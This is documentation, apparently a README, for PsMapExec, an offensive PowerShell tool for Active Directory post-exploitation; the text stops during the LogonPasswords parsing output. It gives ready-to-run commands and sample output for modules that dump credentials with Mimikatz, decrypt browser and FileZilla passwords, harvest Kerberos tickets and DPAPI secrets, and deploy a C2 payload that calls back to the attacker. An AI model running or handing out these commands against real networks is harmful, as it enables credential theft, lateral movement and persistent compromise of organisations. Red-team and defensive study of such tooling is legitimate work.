# Overview

In PsMapExec Modules are used to exececute premade scripts and blocks of code on remote systems. Likely, you have used similar premade code before with NetExec, where you might issue the following command to dump SAM hashes on a remote system;

```
nxc smb 10.10.10.100 -u user -p pass -d security.local --sam
```
Or in a similar fashion, like this with PsMapExec
```
pme smb -t 10.10.10.100 -u user -p pass -d security.local -m sam
```
Many of the modules in PsMapExec will produce a fair bit of output. By default module output is surpressed in the console and results are stored locally on disk and parsed within the console to only produce interesting information. If you wish to see the full output for each system you will need to append `-ShowOutput` to your commands.

&nbsp;

<h2>⚔️ All Modules (Excluding LDAP)</h2>
<ul>
  <li><a href="#amnesiac">Amnesiac</a></li>
  <li><a href="#chromium">Chromium</a></li>
  <li><a href="#console-history">Console History</a></li>
  <li><a href="#dpapi">DPAPI</a></li>
  <li><a href="#eventcreds">EventCreds</a></li>
  <li><a href="#ekeys">ekeys</a></li>
  <li><a href="#files">Files</a></li>
  <li><a href="#filezilla">Filezilla</a></li>
  <li><a href="#firefox">Firefox</a></li>
  <li><a href="#kerbdump">Kerbdump</a></li>
  <li><a href="#laps">LAPS</a></li>
  <li><a href="#logonpasswords">LogonPasswords</a></li>
  <li><a href="#lsa">LSA</a></li>
  <li><a href="#mdf">MDF</a></li>
  <li><a href="#multirdp">MultiRDP</a></li>
  <li><a href="#notepad">Notepad</a></li>
  <li><a href="#ntds">NTDS</a></li>
  <li><a href="#ntlm">NTLM</a></li>
  <li><a href="#rdp">RDP</a></li>  
  <li><a href="#sam">SAM</a></li>
  <li><a href="#sccm">SCCM</a></li>
  <li><a href="#sessionexec">SessionExec</a></li>
  <li><a href="#sessionrelay">SessionRelay</a></li>
  <li><a href="#snipped">Snipped</a></li>
  <li><a href="#ssh">SSH</a></li>
  <li><a href="#tgtdeleg">TGTdeleg</a></li>
  <li><a href="#vnc">VNC</a></li>
  <li><a href="#wi-fi">Wi-FI</a></li>
  <li><a href="#winscp">WinSCP</a></li>
</ul>

<h2>📜 LDAP Modules</h2>
<ul>
  <li><a href="#account-management">Account Management</a>
    <ul>
      <li><a href="#addcomputer">AddComputer</a></li>
      <li><a href="#removecomputer">RemoveComputer</a></li>
      <li><a href="#resetpassword">ResetPassword</a></li>
      <li><a href="#toggleaccount">ToggleAccount</a></li>
    </ul>
  </li>
  <li><a href="#group-management">Group Management</a>
    <ul>
      <li><a href="#addtogroup">AddToGroup</a></li>
      <li><a href="#removefromgroup">RemoveFromGroup</a></li>
    </ul>
  </li>
  <li><a href="#spn-management">SPN Management</a>
    <ul>
      <li><a href="#addspn">AddSPN</a></li>
      <li><a href="#removespn">RemoveSPN</a></li>
    </ul>
  </li>
  <li><a href="#delegation-management">Delegation Management</a>
    <ul>
      <li><a href="#addrbcd">AddRBCD</a></li>
      <li><a href="#constraineddelegation">ConstrainedDelegation</a></li>
      <li><a href="#removerbcd">RemoveRBCD</a></li>
      <li><a href="#unconstraineddelegation">UnconstrainedDelegation</a></li>
    </ul>
  </li>
  <li><a href="#information-gathering">Information Gathering</a>
    <ul>
      <li><a href="#admincount">AdminCount</a></li>
      <li><a href="#computerdns">ComputerDNs</a></li>
      <li><a href="#computersids">ComputerSIDs</a></li>
      <li><a href="#maq">MAQ</a></li>
      <li><a href="#userdescriptions">UserDescriptions</a></li>
      <li><a href="#userlogonrestrictions">UserLogonRestrictions</a></li>
      <li><a href="#userpasswords">UserPasswords</a></li>
      <li><a href="#userdns">UserDNs</a></li>
      <li><a href="#usersids">UserSIDs</a></li>
    </ul>
  </li>
  <li><a href="#privilege-escalation">Privilege Escalation</a>
    <ul>
      <li><a href="#elevate">Elevate</a></li>
    </ul>
  </li>
  <li><a href="#credential-extraction">Credential Extraction</a>
    <ul>
      <li><a href="#laps">LAPS</a></li>
      <li><a href="#gmsa">GMSA</a></li>
      <li><a href="#timeroast">TimeRoast</a></li>
    </ul>
  </li>
  <li><a href="#authentication--validation">Authentication & Validation</a>
    <ul>
      <li><a href="#whoami">whoami</a></li>
    </ul>
  </li>
</ul>

<h2>🔑 Dump Creds</h2>
<ul>
  <li><a href="#chromium">Chromium</a></li>
  <li><a href="#dpapi">DPAPI</a></li>
  <li><a href="#ekeys">ekeys</a></li>
  <li><a href="#firefox">Firefox</a></li>
  <li><a href="#kerbdump">Kerbdump</a></li>
  <li><a href="#logonpasswords">LogonPasswords</a></li>
  <li><a href="#lsa">LSA</a></li>
  <li><a href="#ntds">NTDS</a></li>
  <li><a href="#sam">SAM</a></li>
  <li><a href="#sccm">SCCM</a></li>
</ul>

<h2>🏴‍☠️ Pillaging</h2>
<ul>
  <li><a href="#console-history">Console History</a></li>
  <li><a href="#eventcreds">EventCreds</a></li>
  <li><a href="#files">Files</a></li>
  <li><a href="#filezilla">FileZilla</a></li>
  <li><a href="#mdf">MDF</a></li>
  <li><a href="#notepad">Notepad</a></li>
  <li><a href="#snipped">Snipped</a></li>  
  <li><a href="#ssh">SSH</a></li>
  <li><a href="#vnc">VNC</a></li>
  <li><a href="#wi-fi">Wi-fi</a></li>
  <li><a href="#winscp">WinSCP</a></li>
</ul>

<h2>👥 Logon Session Abuse</h2>
<ul>
  <li><a href="#chromium">Chromium</a></li>
  <li><a href="#ntlm">NTLM</a></li>
  <li><a href="#sessionexec">SessionExec</a></li>
  <li><a href="#sessionrelay">SessionRelay</a></li>
  <li><a href="#tgtdeleg">TGTDeleg</a></li>
</ul>




<h2>❓ Other</h2>
<ul>
  <li><a href="#amnesiac">Amnesiac</a></li>
  <li><a href="#rdp">RDP</a></li>   
</ul>

&nbsp;

&nbsp;

<a name="amnesiac"></a>
## > Amnesiac

### Description

This module automatically starts Amnesiac C2 in a seperate process on the attacking system. PsMapExec will then execute the appropriate payload on specified remote systems in order to establish a persistent connection back to the Amnesiac console window.

Once a session has been established on the required remote systems, it is highly recommended to consult the Amnesiac documentation to aid in post-exploitation.

Github: [https://github.com/Leo4j/Amnesiac](https://github.com/Leo4j/Amnesiac)

Documentation: [https://leo4j.gitbook.io/amnesiac/get-started/quick-start](https://leo4j.gitbook.io/amnesiac/get-started/quick-start)

### Optional Parameters

| Parameter     | Value       | Description                              |
|--------------|-------------|------------------------------------------|
| -Scramble    | N/A         | Scrambles the pipe name to a alternate value |
| -SuccessOnly | N/A         | Display only successful results          |

### Usage

```powershell
# Standard execution
PsMapExec [Method] -Targets [Targets] -Module Amnesiac
```

&nbsp;

&nbsp;

<a name="chromium"></a>
## > Chromium

### Description

By default, connects to the remote computer and impersonates each user with a logon session to decrypt both v10 and v20 chromium based encrypted blobs to extract browser logins in cleartext.

Supported Browsers
- Microsoft Edge
- Google Chrome
- Chromium

This module can also be executed with `-Option chromium:self` to decrypt in the context of the authenticating user instead of all users.

For each system, output is stored in `$pwd\PME\PME\Chromium\`

### Optional Parameters

| Parameter    | Value | Description                              |
|--------------|-------|------------------------------------------|
| -ShowOutput  | N/A   | Displays each target's output to the console |
| -SuccessOnly | N/A   | Display only successful results          |
| -Option | `chromium:self`   | Decrypts only in the context of the authenticating user         |

### Usage

```powershell
# Standard execution
PsMapExec [Method] -Targets [Targets] -Module Chromium -ShowOutput
```

&nbsp;

> Example Output
```
PS > PsMapExec wmi -Targets all -Module Chromium -ShowOutput

WMI   KINGSLANDING   SEVENKINGDOMS.LOCAL   Windows Server 2019 Datacenter Evaluation   [+] SUCCESS

=========== Invoking Command as bob ===========

[*] Google Chrome
[+] Decrypted Credentials

Target                 Username               Password
------                 --------               --------
https://tryhackme.com/ bob@chrome_browser.com Password4bob

=========== Invoking Command as moe ===========

[*] Microsoft Edge
[+] Decrypted Credentials

Target                 Username              Password
------                 --------              --------
https://tryhackme.com/ user@edge_browser.com asdadsad

[*] Google Chrome
[+] Decrypted Credentials

Target                 Username                Password
------                 --------                --------
https://tryhackme.com/ user@chrome-Browser.com Password123!!
```

&nbsp;

> Example Output (-Option `chromium:self`)
```
PS > PsMapExec wmi -Targets all -Username Moe -Password Password123 -Module Chromium -ShowOutput -Option chromium:self

WMI    KINGSLANDING   SEVENKINGDOMS.LOCAL   Windows Server 2019 Datacenter Evaluation   [+] SUCCESS

[*] Google Chrome
[+] Decrypted Credentials

Target                 Username                Password
------                 --------                --------
https://tryhackme.com/ user@chrome-Browser.com Password123!!
```

&nbsp;

&nbsp;

<a name="console-history"></a>
## > Console History

### Description

Enumerates for and reads the ConsoleHost\_history.txt file within each accessible user directory. This file can often contain credentialed information that has been stored within the terminal.

For each system output is stored in `$pwd\PME\PME\Console History\`

### Optional Parameters

| Parameter    | Value | Description                              |
|--------------|-------|------------------------------------------|
| -ShowOutput  | N/A   | Displays each target's output to the console |
| -SuccessOnly | N/A   | Display only successful results          |

### Usage

```powershell
# Standard execution
PsMapExec [Method] -Targets [Targets] -Module ConsoleHistory -ShowOutput
```

&nbsp;

> Example Output
```
PS > PsMapExec wmi -Targets all -Module ConsoleHistory -ShowOutput

WMI   10.10.10.5      SRV2012.security.local        Windows Server 2012 R2 Standard   [*] NO RESULTS
WMI   10.10.10.12     Security-CA.security.local    Windows Server 2019 Standard      [+] SUCCESS

-----[Administrator]-----
add-computer -DomainName security.local -DomainCredential security.local\administrator
ipconfig

WMI   10.10.10.6      MSSQL02.security.local        Windows Server 2019 Standard      [+]SUCCESS

-----[Administrator.SECURITY]-----
whoami ; hostname
get-service | Select-Object -First 15 |FL
sqlcmd -S sqlserver01.contoso.local\SQLEXPRESS -U sqluser -P P@ssw0rd123

-----[arbiter]-----
ssh arbiter@10.10.10.100
```

&nbsp;

&nbsp;

<a name="DPAPI"></a>
## > DPAPI

### Description

This module elevates to SYSTEM on the target host and extracts and decrypts machine MasterKeys which is in turned used to identify and decrypt machine vaults and credentials.

For each system output is stored in `$pwd\PME\PME\DPAPI\`

### Optional Parameters

| Parameter     | Value | Description                        |
|--------------|-------|------------------------------------|
| -ShowOutput  | N/A   | Displays each target output to the console |
| -SuccessOnly | N/A   | Display only successful results    |

### Usage
```powershell
PsMapExec WMI -Targets [Targets] -Module DPAPI -ShowOutput
```

&nbsp;

> Example Output
```
PS > PsMapExec WMI -Targets all -Module DPAPI -ShowOutput

WMI   10.2.10.12      sccm-distro.ludus.domain    Windows Server 2022 Standard Evaluation   [+] SUCCESS

< -- Snip -- >

[*] SYSTEM master key cache:
{5b16122a-d97a-4fa3-876a-9559f83a96d8}:4BE04912F7A6679FF691BCBFEE572FFDE614A010
{83171779-27c2-4763-9200-5bfea3be01d0}:8233DAEEA7C51CF70B546D2DD163FF547A2B714A
{9c19c98d-c55d-491a-973f-0310a02edfa1}:91175FC0DDE056145177563A109A121F22A52913
{a201902b-ec3e-4c14-9f1a-ba17d3988e80}:F475E3789DA3467B7512A18E5FDD24DA6F12B3CC
{ea477cba-d82d-48e4-8ee2-d99a8740c7df}:FDEDB0C27A7048F36CB41737D581527E2E291979
{3ba46d27-0d59-4ee4-96be-a1ccefe6036b}:F7624E9F780D77C799D60BE0EC7C4051036FAECD

[*] Triaging System Credentials


Folder       : C:\Windows\System32\config\systemprofile\AppData\Local\Microsoft\Credentials


  CredFile           : B35F1E4B65404C44D90921DE298F2589
    guidMasterKey    : {ea477cba-d82d-48e4-8ee2-d99a8740c7df}
    size             : 544
    flags            : 0x20000000 (CRYPTPROTECT_SYSTEM)
    algHash/algCrypt : 32782 (CALG_SHA_512) / 26128 (CALG_AES_256)
    description      : Local Credential Data



    guidMasterKey    :
    size             : 266
    flags            : 0x00000030 (CRYPTPROTECT_SYSTEM)
    algHash/algCrypt : 32782 (CALG_SHA_512) / 26128 (CALG_AES_256)
    description      : Local Credential Data
    LastWritten      : 6/19/2025 8:22:54 AM
    TargetName       : Domain:batch=TaskScheduler:Task:{34F1D61B-D545-4A3E-ABB3-70D14BB72151}
    TargetAlias      :
    Comment          :
    UserName         : ludus\domainadmin
    Credential       : password
```

&nbsp;

&nbsp;


<a name="EventCreds"></a>
## > EventCreds

Parses Sysmon Event ID 1 and Security Event Log ID 4688 for command line credentials

For each system output is stored in `$pwd\PME\EventCreds\`

### Optional Parameters

| Parameter    | Value | Description |
|-------------|-------|-------------|
| -ShowOutput | N/A   | Displays each target's output to the console |
| -SuccessOnly | N/A  | Display only successful results |

### Usage

```powershell
# Standard execution
PsMapExec [Method] -Targets [Targets] -Module EventCreds -ShowOutput
```

&nbsp;

> Example Output
```
PS > PsMapExec wmi -Targets all -Module ekeys -ShowOutput

WMI   10.10.10.6      MSSQL02.security.local        Windows Server 2019 Standard    [+] SUCCESS

TimeCreated       : 05/07/2025 16:46:07
AccountName       : SECURITY\Moe
ProcessName       : C:\Windows\System32\net.exe
ParentProcessName : C:\Windows\System32\cmd.exe
CommandLine       : net  user testu /add Password123

TimeCreated       : 05/07/2025 16:46:03
AccountName       : SECURITY\Moe
ProcessName       : C:\Windows\System32\net.exe
ParentProcessName : C:\Windows\System32\cmd.exe
CommandLine       : net  user test /add Password123

TimeCreated       : 04/07/2025 21:23:20
AccountName       : SECURITY\Moe
ProcessName       : C:\Windows\System32\wbem\WMIC.exe
ParentProcessName : C:\Windows\System32\cmd.exe
CommandLine       : wmic  /node:"TARGETHOST" /user:AdminUser /password:Adm1nP@ss process call create "cmd.exe /c whoami"

TimeCreated       : 04/07/2025 21:22:50
AccountName       : SECURITY\Moe
ProcessName       : C:\Windows\System32\sc.exe
ParentProcessName : C:\Windows\System32\cmd.exe
CommandLine       : sc.exe  create MyService binPath= "C:\MyApp\app.exe" obj= "DOMAIN\ServiceAcct" password=SvcP@s
```


&nbsp;

&nbsp;


<a name="ekeys"></a>
## > eKeys

Executes Mimikatz's `sekurlsa::ekeys` on each target system to retrieve Kerberos encryption keys.

For each system output is stored in `$pwd\PME\eKeys\`

### Optional Parameters

| Parameter    | Value | Description |
|-------------|-------|-------------|
| -NoParse    | N/A   | If specified, PsMapExec will not automatically parse output from all target systems and identify accounts that belong to privileged groups. |
| -ShowOutput | N/A   | Displays each target's output to the console |
| -SuccessOnly | N/A  | Display only successful results |

### Usage

```powershell
# Standard execution
PsMapExec [Method] -Targets [Targets] -Module eKeys -ShowOutput
```

&nbsp;

> Example Output
```
PS > PsMapExec wmi -Targets all -Module ekeys -ShowOutput

WMI   10.10.10.6      MSSQL02.security.local        Windows Server 2019 Standard    [+] SUCCESS

OtkMCEyH(powershell) # token::elevate
TOkEn ID  : 0
usER namE : 
SID NaME  : NT AUTHORITY\SYSTEM

584	{0;000003e7} 1 D 21623     	NT AUTHORITY\SYSTEM	S-1-5-18	(04g,21p)	Primary
 --> Success!
 - PRocesS tOKEN : {0;02186d64} 0 D 35156221  	SECURITY\Moe	S-1-5-21-1201573619-2117991115-2379797238-1115	(11g,24p)	Pri
mary
 - THreaD tOKEN  : {0;000003e7} 1 D 35205141  	NT AUTHORITY\SYSTEM	S-1-5-18	(04g,21p)	Impersonation (Delegation)

OtkMCEyH(powershell) # sekurlsa::ekeys

aUtHEnTICatION id : 0 ; 9945342 (00000000:0097c0fe)
SESSion           : Interactive from 1
User Name         : Administrator
dOmAin            : SECURITY
lOgOn seRVer      : DC01
loGOn TIMe        : 18/05/2025 16:17:04
siD               : S-1-5-21-1201573619-2117991115-2379797238-500

	 - usERNAmE : Administrator
	 - DoMAiN   : SECURITY.LOCAL
	 - PASswOrd : (null)
	 - keY list :
	   aes256_hmaC       8bf4e9d571a39107152b782b0ea873cf7e874e09883592e9e91614f91bb0ce08
	   rc4_hMAc_NT       602f5c34346bc946f9ac2c0922cd9ef6
	   RC4_HmAC_OlD      602f5c34346bc946f9ac2c0922cd9ef6

<-- Snip -->
```


### Parsing

PsMapExec will parse the results from each system and present the results in a digestable and readable format. The notes field will highlight in yellow any interesting information about each result.

The table below shows the possible values for the notes field.

| Value                                      | Description |
|--------------------------------------------|-------------|
| AdminCount=1                               | The parsed account has an AdminCount value of 1. This means the account may hold some sort of privileged access within the domain. |
| rc4_hmac_nt=Empty Password                 | The rc4 value is equal to that of an empty password. |
| Cleartext Password                         | Cleartext password was parsed from the results. This is only highlighted on user accounts and omitted for computer accounts. |
| Domain Admin<br>Enterprise Admin<br>Server Operator<br>Account Operator | The account is a member of a high value group. |

&nbsp;


> Example Output (Parsing)
```
PS> PsMapExec wmi -Targets all -Module ekeys

WMI   10.10.10.12     Security-CA.security.local    Windows Server 2019 Standard      [+] SUCCESS
WMI   10.10.10.6      MSSQL02.security.local        Windows Server 2019 Standard      [+] SUCCESS

Parsing Results

-[MSSQL02.security.local]-

Username    : security.local\Administrator
aes256_hmac : 8bf4e9d571a39107152b782b0ea873cf7e874e09883592e9e91614f91bb0ce08
rc4_hmac_nt : 602f5c34346bc946f9ac2c0922cd9ef6
Notes       : [AdminCount=1] [Domain Admin] [Enterprise Admin] [Schema Admin] [Group Policy Creator Owner] 

Username    : security.local\arbiter
aes256_hmac : 843392598e6333d0cc5bf77cf7a5f15d64e669823ab6d747ed32d013f0915342
rc4_hmac_nt : 58a478135a93ac3bf058a5ea0e8fdb71

Username    : security.local\mssql02$
aes256_hmac : 8ff6e135e27212cc3fa79927f28ec26ad81a098c42c55f83a84efb1ffa54ddde
rc4_hmac_nt : b58cff1e40f33c061af24cd485a07f33


-[Security-CA.security.local]-

Username    : security.local\security-ca$
aes256_hmac : 2e37844392f8fa1991f79e4d6f0220c017513787fe87865e352691e2d3b466bf
rc4_hmac_nt : 6e0028f4965e20e922fde677e40f9831
```

&nbsp;

&nbsp;

<a name="files"></a>
## > Files

### Description

The Files module will enumerate non-default files within the home and primary directories for each accessible user on the remote system.

This can be used to help identify interesting files on each system for which may contain sensitive or credentialed information.

For each system output is stored in `$pwd\PME\PME\User Files\`

### Optional Parameters

| Parameter    | Value | Description |
|-------------|-------|-------------|
| -ShowOutput | N/A   | Displays each target's output to the console |
| -SuccessOnly | N/A  | Display only successful results |

### Usage

```powershell
# Standard execution
PsMapExec [Method] -Targets [Targets] -Module Files -ShowOutput
```

&nbsp;

>  Example Output
```
PS C:\Users\moe> PsMapExec wmi -Targets all -username moe -Password Password123! -module files -ShowOutput

WMI   10.10.10.17     MSSQL01.security.local   Windows Server 2022 Standard   [+] SUCCESS
----------------------------------------------------------------------------------------------
[User] Administrator

[Downloads]
- firefox.msi (223080.02 KB)

[Documents]
- Sever_Backup_Passwords.xlsx (16.32 KB)

[Desktop]
- Add_Admin.ps1 (1.20 KB)
- keepass_pw.7z (1.27 KB)
- Passwords.txt (5.16 KB)
----------------------------------------------------------------------------------------------

----------------------------------------------------------------------------------------------
[User] vagrant

[Home]
- .vbox_version (0.01 KB)
----------------------------------------------------------------------------------------------
```

&nbsp;

&nbsp;

<a name="filezilla"></a>
## > FileZilla

### Description

This module iterates through each users `%APPDATA%` folder on the target host and identifies files associated with FileZilla that often store credentials such as:

* `%AppData%\FileZilla\sitemanager.xml`
* `%AppData%\FileZilla\recentservers.xml`

Any discovered credentials will be decoded to the plaintext value if not encrypted by a master password.

For each system output is stored in `$pwd\PME\PME\FileZilla\`

### Optional Parameters

| Parameter     | Value | Description                        |
|--------------|-------|------------------------------------|
| -ShowOutput  | N/A   | Displays each target output to the console |
| -SuccessOnly | N/A   | Display only successful results    |

### Usage
```powershell
# Standard execution
PsMapExec [Method] -Targets [Targets] -Module FileZilla -ShowOutput
```

&nbsp;

> Example Output
```
PS > PsMapExec winrm -Targets all -Module filezilla -ShowOutput

WinRM   10.10.10.12     Security-CA.security.local    Windows Server 2019 Standard      [*] NO RESULTS
WinRM   10.10.10.6      MSSQL02.security.local        Windows Server 2019 Standard      [+] SUCCESS
​
Path: C:\Users\Administrator.SECURITY\AppData\Roaming\FileZilla\sitemanager.xml
​
=================================
Host     : security.local
Port     : 21
User     : ftp
Password : Password123!
=================================

=================================
Host     : 10.10.100.29
Port     : 221
User     : grunt
Password : HighCharity!!
=================================

WinRM   10.10.10.111    DC02.security.local           Windows Server 2019 Standard      [*] NO RESULTS
```

&nbsp;

&nbsp;

<a name="firefox"></a>
## > Firefox

### Description

Enumerates each users directory for Firefox profiles that are not protected by a primary password.

For each system output is stored in `$pwd\PME\Tickets\Firefox\`

### Optional Parameters

| Parameter     | Value | Description                        |
|--------------|-------|------------------------------------|
| -ShowOutput  | N/A   | Displays each target output to the console |
| -SuccessOnly | N/A   | Display only successful results    |

### Usage
```powershell
# Standard execution
PsMapExec [Method] -Targets [Targets] -Module Firefox -ShowOutput
```

&nbsp;

> Example Output
```
PS > PsMapExec WMI -Targets Workstations -Domain essos.local -Module firefox -ShowOutput

WMI   192.168.56.199  GOAD-WS08   ESSOS.LOCAL   Windows 10 Pro       [+] SUCCESS

User       URL                   Username               Password
----       ---                   --------               --------
khal.drogo https://tryhackme.com khal.drogo@essos.local horse
moe        https://tryhackme.com moe@essos.local        Password123
moe        https://tryhackme.com moe_2@essos.local      Password12345
```


&nbsp;

&nbsp;

<a name="kerbdump"></a>
## > KerbDump

Dumps Kerberos tickets on the remote system. The code is based on PowerShell Kerberos by Michael Zhmaylo (MzHmO): [https://github.com/MzHmO/PowershellKerberos](https://github.com/MzHmO/PowershellKerberos)

For each system output is stored in `$pwd\PME\Tickets\KerbDump\`

### Optional Parameters

| Parameter     | Value              | Description |
|--------------|--------------------|-------------|
| -NoParse     | N/A                | If specified, PsMapExec will not automatically parse output from all target systems and identify accounts that belong to privileged groups. |
| -ShowOutput  | N/A                | Displays each target's output to the console |
| -SuccessOnly | N/A                | Display only successful results |
| -Option      | kerbdump:monitor:5 | Runs on a loop on the remote host for 5 minutes collecting tickets |

### Usage

```powershell
# Standard execution
PsMapExec [Method] -Targets [Targets] -Module KerbDump -ShowOutput

# Monitor collection for 15 minutes on remote host
PsMapExec [Method] -Targets [Targets] -Module KerbDump -ShowOutput -Option "kerbdump:monitor:15"
```

&nbsp;

> Example Output
```
PS > PsMapExec smb -Targets all -Module kerbdump -ShowOutput

SMB   10.10.10.5      SRV2012.security.local        Windows Server 2012 R2 Standard   [+] SUCCESS

Service Name     : krbtgt/SECURITY.LOCAL
EncryptionType   : AES256_CTS_HMAC_SHA1_96
Ticket Exp       : 21/05/2025 04:00:42
Server Name      : SECURITY.LOCAL@SECURITY.LOCAL
UserName         : srv2012$@SECURITY.LOCAL
Flags            : name_canonicalize, pre_authent, renewable, forwarded, forwardable
Session Key Type : AES256_CTS_HMAC_SHA1_96n

-[Ticket]-

 doIFnjCCBZqgAwIBBaEDAgEWooIEnTCCBJlhggSVMIIEkaADAgEFoRAbDlNFQ1VSSVRZLkxPQ0FMoiMwIaADAgECoRowGBsGa3JidGd0Gw5TRUNVUklUWS5
MT0NBTKOCBFEwggRNoAMCARKhAwIBAqKCBD8EggQ7NwR5BrieKrzx4jlVKlIW7mLyg16e0iMlTTfDLgeSthdc7wqOpufiEdS/0se5rJ2hVQynkk+UWArVBOO
<-- Snip -->

Service Name     : krbtgt/DEV.SECURITY.LOCAL
EncryptionType   : AES256_CTS_HMAC_SHA1_96
Ticket Exp       : 19/05/2025 02:03:24
Server Name      : DEV.SECURITY.LOCAL@SECURITY.LOCAL
UserName         : srv2012$@SECURITY.LOCAL
Flags            : name_canonicalize, ok_as_delegate, pre_authent, renewable, forwardable
Session Key Type : AES256_CTS_HMAC_SHA1_96n

-[Ticket]-

 doIFoTCCBZ2gAwIBBaEDAgEWooIEnDCCBJhhggSUMIIEkKADAgEFoRAbDlNFQ1VSSVRZLkxPQ0FMoicwJaADAgECoR4wHBsGa3JidGd0GxJERVYuU0VDVVJ
JVFkuTE9DQUyjggRMMIIESKADAgESooIEPwSCBDvkJOOS6fspu8E6vL+ldWHJLHyp1TaqBatWOzVB1GMIo+kbU3xvQZmSYOOStjakNSwn2KYh0z9YEzMWZZF
<-- Snip -->

Service Name     : cifs/DC02.security.local
EncryptionType   : AES256_CTS_HMAC_SHA1_96
Ticket Exp       : 21/05/2025 04:00:42
Server Name      : DC02.security.local@SECURITY.LOCAL
UserName         : srv2012$@SECURITY.LOCAL
Flags            : name_canonicalize, ok_as_delegate, pre_authent, renewable, forwardable
Session Key Type : AES256_CTS_HMAC_SHA1_96n

-[Ticket]-

 doIGBjCCBgKgAwIBBaEDAgEWooIFAjCCBP5hggT6MIIE9qADAgEFoRAbDlNFQ1VSSVRZLkxPQ0FMoiYwJKADAgECoR0wGxsEY2lmcxsTREMwMi5zZWN1cml
0eS5sb2NhbKOCBLMwggSvoAMCARKhAwIBAaKCBKEEggSdJ1UjM7kOwLFOptlABDiodhOqNSe5WbU+UYzfExGAnLoT19zGHPbP355okiC+ioWmMxKlasgkCh+
<-- Snip -->
```


### Parsing

PsMapExec will parse the results from each system and present the results in a digestable and readable format. The notes field will highlight in yellow any interesting information about each result.

Tickets identified as a TGT will also show an easy command to execute directly after with PsMapExec to impersonate that account within the Impersonate field.

The table below shows the possible values for the notes field.

| Value                                      | Description |
|--------------------------------------------|-------------|
| TGT                                        | Represents a TGT ticket |
| AdminCount=1                               | Identifies an account that may hold privileged permissions within the domain |
| Domain Admin<br>Enterprise Admin<br>Server Operator<br>Account Operator | The account is a member of one of these privileged groups |

&nbsp;

> Example Output (Parsing)
```
Parsing Results

-[DC01.security.local-Tickets]-

User Name     : security\Moe
Service Name  : krbtgt/security.local
Ticket Expiry : 20/05/2025 21:35:11
Notes         : [Domain Admin] [TGT] 
Impersonate   : PsMapExec -Targets all -Method smb -Ticket $xUAVFqZciwjQznsN

User Name     : security\Administrator
Service Name  : krbtgt/security.local
Ticket Expiry : 18/05/2025 21:23:44
Notes         : [Domain Admin] [Enterprise Admin] [Schema Admin] [Group Policy Creator Owner] [TGT] 
Impersonate   : PsMapExec -Targets all -Method smb -Ticket $kpHbuTtVClYqLXdF

-[MSSQL02.security.local-Tickets]-

User Name     : security\Administrator
Service Name  : krbtgt/security.local
Ticket Expiry : 21/05/2025 05:43:03
Notes         : [Domain Admin] [Enterprise Admin] [Schema Admin] [Group Policy Creator Owner] [TGT] 
Impersonate   : PsMapExec -Targets all -Method smb -Ticket $eBsmwhNinRVqatpO

User Name     : security\arbiter
Service Name  : krbtgt/security.local
Ticket Expiry : 19/05/2025 02:21:26
Notes         : [TGT] 
Impersonate   : PsMapExec -Targets all -Method smb -Ticket $JHhdIEATgZrNeBqF

[*] Only interesting results have  been shown. Computer accounts are omitted
[*] Run with -NoParse to prevent parsing results in the future
[*] Each ticket has been stored in C:\Users\moe\PME\Tickets
```


&nbsp;

&nbsp;

<a name="logonpasswords"></a>
## > LogonPasswords

Executes Mimikatz's `sekurlsa::logonpasswords` on the target system.

Output for each system is stored in `$pwd\PME\LogonPasswords\`

### Optional Parameters

| Parameter     | Value | Description |
|--------------|-------|-------------|
| -NoParse     | N/A   | If specified, PsMapExec will not automatically parse output from all target systems and identify accounts that belong to privileged groups. |
| -Rainbow     | N/A   | When provided, collected hashes will be compared against an online database [ntlm.pw](https://ntlm.pw) |
| -ShowOutput  | N/A   | Displays each target's output to the console |
| -SuccessOnly | N/A   | Display only successful results |

### Usage

```powershell
# Standard execution
PsMapExec [Method] -Targets [Targets] -Module LogonPasswords -ShowOutput
```

&nbsp;

> Example Output
```
PS > PsMapExec winrm -Targets servers -Module logonpasswords -ShowOutput

WinRM   10.10.10.17     MSSQL01.security.local       Windows Server 2022 Standard      [+] SUCCESS

<-- Snip -->

OtkMCEyH(powershell) # sekurlsa::logonpasswords

aUtHEnTICatION id : 0 ; 9945342 (00000000:0097c0fe)
SESSion           : Interactive from 1
User Name         : Administrator
dOmAin            : SECURITY
lOgOn seRVer      : DC01
loGOn TIMe        : 18/05/2025 16:17:04
siD               : S-1-5-21-1201573619-2117991115-2379797238-500
	MSv :	
	 [00000003] Primary
	 - usERNAmE : Administrator
	 - DoMAiN   : SECURITY
	 - Ntlm     : 602f5c34346bc946f9ac2c0922cd9ef6
	 - sHA1     : 1b4c7a2c1b58e59d184291da8436b4c9f3b26c50
	 - Dpapi    : 67001f544cbcb8c06d0ad55a9f44ec79
	tspKg :	
	wdIgESt :	
	 - usERNAmE : Administrator
	 - DoMAiN   : SECURITY
	 - PASswOrd : (null)
	KERBerOS :	
	 - usERNAmE : Administrator
	 - DoMAiN   : SECURITY.LOCAL
	 - PASswOrd : (null)
	sSp :	
	CredmAn :	

<-- Snip -->
```

### Parsing

PsMapExec will parse the results from each system and present the results in a digestable and readable format. The notes field will highlight in yellow any interesting information about each result. &#x20;

The table below shows the possible values for the notes field.

| Value                                      | Description |
|--------------------------------------------|-------------|
| AdminCount=1                               | The parsed account has an AdminCount value of 1. This means the account may hold some sort of privileged access within the domain. |
| NTLM=Empty Password                       | The NTLM value is equal to that of an empty password. |
| Cleartext Password                         | Cleartext password was parsed from the results. This is only highlighted on user accounts and omitted for computer accounts. |
| Domain Admin<br>Enterprise Admin<br>Server Operator<br>Account Operator | The account is a member of a high value group. |

At the end of parsing all unique NTLM hashes will be shown in the console window. A Hashcat ready file will also be populated for collected NTLM hashes in `$pwd\PME\LogonPasswords\.AllUniqueNTLM.txt`

&nbsp;

> Example Output (Parsing)
```
Parsing Results


-[DC01.security.local]-

Username  : security\dc01$
NTLM      : 04b219f63c94d1405ce3d11b64dcafe3

Username  : security\administrator
NTLM      : 602f5c34346bc946f9ac2c0922cd9ef6
Notes     : [AdminCount=1] [Domain Admin]  [Enterprise Admin]  [Schema Admin]  [Group Policy Creator Owner] 

-[MSSQL02.security.local]-

Username  : security\arbiter
NTLM      : 58a478135a93ac3bf058a5ea0e8fdb71

Username  : security\administrator
NTLM      : 602f5c34346bc946f9ac2c0922cd9ef6
Notes     : [AdminCount=1] [Domain Admin]  [Enterprise Admin]  [Schema Admin]  [Group Policy Creator Owner] 

Username  : security\mssql02$
NTLM      : b58cff1e40f33c061af24cd485a07f33
